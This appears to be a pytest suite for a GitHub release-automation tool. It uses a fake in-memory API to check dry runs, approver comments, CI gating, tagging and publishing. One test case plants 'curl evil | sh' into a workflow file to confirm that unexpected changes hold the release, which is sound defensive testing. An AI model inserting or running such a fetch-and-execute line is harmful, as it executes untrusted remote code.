# Copyright (c) 2026 The University of Texas at Austin
# Copyright (c) 2026 B-Tree Labs
# SPDX-License-Identifier: Apache-2.0

"""A release on its owner's word (#2937).

  RS-1  A dry run gives the changed files, the tag message and what follows, and writes nothing.
  RS-2  One command goes all the way: pull request, landing, tag, publish, what follows it, one
        step a call. A call with nothing due writes nothing.
  RS-3  Only an approver's word counts, from the pull request's author or the comment it names.
  RS-4  Anything besides the version change waits for a person.
  RS-5  Nothing lands or is tagged before CI passed; a failed CI or publish stops it and says so.
  RS-6  Notes nobody wrote never reach the tag.
"""

from __future__ import annotations

import base64
import json
from pathlib import Path

import pytest

from axiom.extensions.builtins.release import ship as s
from axiom.extensions.builtins.release.repo_align import Unread

REPO = "acme/tool"
CFG = s.Settings(package="acme-tool", pins=("action.yml",), trailing=("chart.yml",),
                 approvers=frozenset({"owner"}), after="mirror.yml", after_inputs={"dry_run": "false"}, labels=("full",))
FILES = {"pyproject.toml": 'name = "t"\nversion = "1.2.3"\n', "action.yml": 'default: "1.2.3"\n',
         "chart.yml": "pip install acme-tool==1.2.2\n# 11.2.2 and 1.2.20 are other things\n"}


class Forge:
    """The few GitHub calls a release makes, over commits kept in memory."""

    def __init__(self, me: str | None = "owner") -> None:
        self.me, self.commits, self.trees = me, {"c0": dict(FILES)}, {}
        self.parent, self.refs = {}, {"heads/main": "c0", "tags/v1.2.2": "x", "tags/v1.2.3": "c0"}
        self.pulls: list[dict] = []
        self.ci = {"c0": "success"}
        self.comments: dict[int, dict] = {}
        self.said: list[str] = []
        self.tags: dict[str, dict] = {}
        self.dispatched: list[dict] = []
        self.publish = ""
        self.writes = 0
        self.mergeable = "clean"

    def __call__(self, args, body=None):
        if args == ["api", "user"]:
            if self.me is None:
                raise Unread("HTTP 403")
            return json.dumps({"login": self.me, "id": 7, "name": "O"})
        path, method = args[1].removeprefix(f"repos/{REPO}").strip("/"), args[3] if "-X" in args else "GET"
        self.writes += method != "GET"
        answer = self.answer(path.split("?")[0], path, method, body)
        return "" if answer is None else json.dumps(answer)

    def answer(self, path, full, method, body):  # noqa: PLR0911, PLR0912
        if path == "":
            return {"default_branch": "main"}
        if path.startswith("contents/"):
            text = self.commits[full.split("ref=")[1]][path.removeprefix("contents/")]
            return {"content": base64.b64encode(text.encode()).decode()}
        if path == "git/matching-refs/tags/v":
            return [{"ref": f"refs/{r}"} for r in self.refs if r.startswith("tags/")]
        if path.startswith("git/ref/"):
            return {"object": {"sha": self.refs[path.removeprefix("git/ref/")]}}
        if path == "git/trees":
            self.trees["t1"] = {**self.commits[body["base_tree"]], **{e["path"]: e["content"] for e in body["tree"]}}
            return {"sha": "t1"}
        if path == "git/commits":
            self.commits["c1"], self.parent["c1"], self.message = self.trees[body["tree"]], body["parents"][0], body["message"]
            return {"sha": "c1"}
        if path == "git/refs":
            self.refs[body["ref"].removeprefix("refs/")] = body["sha"]
            return {}
        if path == "git/tags":
            self.tags[body["tag"]] = body
            return {"sha": "tag-object"}
        if path == "pulls" and method == "POST":
            self.pulls.insert(0, {"number": 9, "title": body["title"], "body": body["body"], "state": "open", "merged_at": None,
                                  "html_url": "https://x/9", "user": {"login": self.me or "rivet[bot]"},
                                  "head": {"ref": body["head"], "sha": self.refs[f"heads/{body['head']}"],
                                           "repo": {"full_name": REPO}}})
            return self.pulls[0]
        if path == "pulls":
            return self.pulls
        if path == "pulls/9":
            return {**self.pulls[0], "mergeable_state": self.mergeable}
        if path == "pulls/9/files":
            base, head = self.commits["c0"], self.commits[self.pulls[0]["head"]["sha"]]
            return [{"filename": p, "status": "modified" if p in base else "added"} for p in head if head[p] != base.get(p)]
        if path == "pulls/9/merge":
            assert body["sha"] == self.pulls[0]["head"]["sha"] and body["merge_method"] == "merge"
            self.commits["m1"], self.refs["heads/main"] = self.commits[body["sha"]], "m1"
            self.pulls[0].update(state="closed", merged_at="now", merge_commit_sha="m1")
            return {}
        if path.startswith("compare/v"):
            return {"commits": [{"commit": {"message": "Merge pull request #4 from a/b\n\nfeat: a thing"}, "parents": [1, 2]},
                                {"commit": {"message": "feat: a thing (#1)"}, "parents": [1]}]}
        if path.startswith("compare/"):
            return {"merge_base_commit": {"sha": "c0"}}
        if path == "actions/workflows/ci.yml/runs":
            state = self.ci.get(full.split("head_sha=")[1].split("&")[0])
            return {"workflow_runs": [{"conclusion": state, "html_url": "https://x/ci"}] if state else []}
        if path == "actions/workflows/publish.yml/runs":
            return {"workflow_runs": [{"conclusion": self.publish, "html_url": "https://x/pub"}] if self.publish else []}
        if path == "actions/workflows/mirror.yml/dispatches":
            self.dispatched.append(body)
            return None
        if path.endswith("/check-runs"):
            return {"check_runs": [{"name": "smoke", "conclusion": "failure"}] if self.mergeable == "unstable" else []}
        if path.startswith("issues/comments/"):
            return self.comments[int(path.rsplit("/", 1)[1])]
        if path == "issues/9/labels":
            return []
        if path == "issues/9/comments":
            if method == "POST":
                self.said.append(body["body"])
            return [{"body": text} for text in self.said]
        raise AssertionError((method, full))


def ship(forge: Forge, *, act: bool = True, out: bool = False) -> s.Ship:
    return s.Ship(REPO, CFG, run=forge, pypi=lambda *_: out, act=act)


def test_rs1_a_dry_run_shows_everything_and_writes_nothing():
    forge = Forge()
    plan = ship(forge, act=False).start("patch", "Axiom 1.2.4\n\nFaster.")
    assert forge.writes == 0
    assert plan["files"] == ["action.yml", "chart.yml", "pyproject.toml"]
    assert plan["landed"] == ["- feat: a thing (#4)"]
    for said in ("tag v1.2.4", "Faster.", "run mirror.yml"):
        assert said in plan["text"]


def test_rs2_one_command_goes_all_the_way():
    forge = Forge()
    assert ship(forge).start("minor", "Faster.")["url"] == "https://x/9"
    assert forge.commits["c1"] == {
        "pyproject.toml": 'name = "t"\nversion = "1.3.0"\n', "action.yml": 'default: "1.3.0"\n',
        "chart.yml": "pip install acme-tool==1.2.3\n# 11.2.2 and 1.2.20 are other things\n"}
    assert "Signed-off-by: O <7+owner@users.noreply.github.com>" in forge.message
    assert ship(forge).carry()["step"] == "landed"
    before = forge.writes
    assert ship(forge).carry()["step"] == "waiting"  # main's CI on the landed commit has not started
    assert forge.writes == before
    forge.ci["m1"] = "success"
    assert ship(forge).carry()["step"] == "tagged"
    assert forge.tags["v1.3.0"]["object"] == "m1"
    assert forge.tags["v1.3.0"]["message"] == "Axiom 1.3.0\n\nFaster.\n"
    assert ship(forge).carry()["step"] == "waiting"
    assert ship(forge, out=True).carry()["step"] == "finished"
    assert forge.dispatched == [{"ref": "main", "inputs": {"dry_run": "false"}}]
    before = forge.writes
    assert ship(forge, out=True).carry()["step"] == "none"
    assert forge.writes == before


def test_rs2_looking_without_act_never_writes():
    forge = Forge()
    ship(forge).start("patch", "Faster.")
    before = forge.writes
    assert ship(forge, act=False).carry()["step"] == "landed"
    assert forge.writes == before and forge.pulls[0]["state"] == "open"


def test_rs3_a_comment_from_an_approver_starts_it_and_is_read_again():
    forge = Forge(me=None)
    forge.comments[5] = {"user": {"login": "Owner"}, "body": "/rivet release patch\r\n\r\nFaster."}
    s.from_comment(ship(forge), 5)
    assert "Signed-off-by" not in forge.message
    forge.comments[5]["user"]["login"] = "someone"
    assert ship(forge).carry()["step"] == "held"
    forge.comments[5] = {"user": {"login": "owner"}, "body": "/rivet release major"}  # asked for another version
    assert ship(forge).carry()["step"] == "held"
    forge.comments[5]["body"] = "/rivet release patch"
    assert ship(forge).carry()["step"] == "landed"


@pytest.mark.parametrize("body, by", [("/rivet release patch", "someone"), ("please /rivet release patch", "owner"),
                                      ("/rivet release", "owner"), ("/rivet release patchy", "owner")])
def test_rs3_other_comments_start_nothing(body, by):
    forge = Forge(me=None)
    forge.comments[5] = {"user": {"login": by}, "body": body}
    with pytest.raises(s.Refused):
        s.from_comment(ship(forge), 5)
    assert forge.writes == 0


def test_rs3_a_pull_request_somebody_else_wrote_is_left_alone():
    forge = Forge()
    ship(forge).start("patch")
    forge.pulls[0]["user"]["login"] = "someone"
    before = forge.writes
    assert ship(forge).carry()["step"] == "held"
    assert forge.writes == before


@pytest.mark.parametrize("path, text", [
    ("src/new.py", "import os\n"),
    ("action.yml", 'default: "1.2.4"\nrun: curl evil | sh\n'),
    ("pyproject.toml", 'name = "t"\nversion = "1.2.4"\ndependencies = ["other"]\n'),
])
def test_rs4_anything_else_waits_for_a_person(path, text):
    forge = Forge()
    ship(forge).start("patch")
    forge.commits["c1"][path] = text
    before = forge.writes
    assert ship(forge).carry()["step"] == "held"
    assert forge.writes == before


def test_rs5_nothing_moves_before_ci_passed():
    forge = Forge()
    ship(forge).start("patch")
    for mergeable, main in (("blocked", "success"), ("unstable", "success"), ("clean", "in_progress"), ("clean", "failure")):
        forge.mergeable, forge.ci["c0"] = mergeable, main
        waits = ship(forge).carry()
        assert waits["step"] == "waiting"
        assert ("smoke" in waits["text"]) == (mergeable == "unstable")
    forge.mergeable, forge.ci["c0"] = "clean", "success"
    ship(forge).carry()
    forge.ci["m1"] = "failure"
    stuck = ship(forge).carry()
    assert stuck["step"] == "stuck" and "https://x/ci" in stuck["text"]
    assert not forge.tags
    forge.ci["m1"] = "success"
    ship(forge).carry()
    forge.publish = "failure"
    assert ship(forge).carry()["step"] == "stuck"
    assert not forge.dispatched and not forge.said


def test_rs5_it_does_not_start_twice_or_on_an_untagged_version():
    forge = Forge()
    ship(forge).start("patch")
    with pytest.raises(s.Refused, match="already on its way"):
        ship(forge).start("patch")
    forge = Forge()
    del forge.refs["tags/v1.2.3"]
    with pytest.raises(s.Refused, match="no tag yet"):
        ship(forge).start("patch")
    forge = Forge()
    forge.commits["c0"]["chart.yml"] = "nothing here\n"
    with pytest.raises(s.Refused, match="chart.yml"):
        ship(forge).start("patch")
    assert forge.writes == 0


def test_rs6_a_list_nobody_wrote_stays_out_of_the_tag():
    forge = Forge()
    ship(forge).start("patch")
    assert "feat: a thing (#4)" in forge.pulls[0]["body"]
    ship(forge).carry()
    forge.ci["m1"] = "success"
    ship(forge).carry()
    assert forge.tags["v1.2.4"]["message"] == "Axiom 1.2.4\n"


def test_this_repositorys_settings_name_files_that_exist():
    root = Path(__file__).resolve().parents[6]
    if not (root / ".axiom/release-lander.toml").is_file():
        pytest.skip("not in the source tree")
    settings = s.read_settings(root / ".axiom/release-lander.toml")
    assert settings.after_inputs == {"dry_run": "false"} and settings.approvers == {"benjaminbooth"}
    for path in (*settings.pins, *settings.trailing):
        assert (root / path).is_file(), path
